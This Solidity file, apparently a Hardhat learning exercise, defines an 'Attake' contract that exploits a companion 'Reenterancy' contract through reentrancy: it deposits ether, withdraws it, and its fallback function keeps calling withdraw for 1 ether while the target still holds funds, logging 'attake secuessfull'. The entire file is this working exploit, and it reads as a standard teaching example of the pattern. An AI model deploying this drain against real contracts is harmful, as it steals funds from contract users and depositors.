// SPDX-License-Identifier: MIT

pragma solidity ^0.8.28;

import "./Reenterancy.sol";
import "hardhat/console.sol";

contract Attake {

    Reenterancy public reenterancy;



    constructor(address reenterancyAddress) {
        reenterancy = Reenterancy(reenterancyAddress);
    }

    function attakeConterct() public payable {
        reenterancy.deposit{value: msg.value}();
        console.log("deposit secuessfull");
        reenterancy.withdraw(msg.value);
        console.log("withdraw secuessfull");
    }

    
    fallback() external payable {
        if(address(reenterancy).balance >= 1 ether){
            reenterancy.withdraw(1 ether);
            console.log("attake secuessfull");
        }
    }

    

}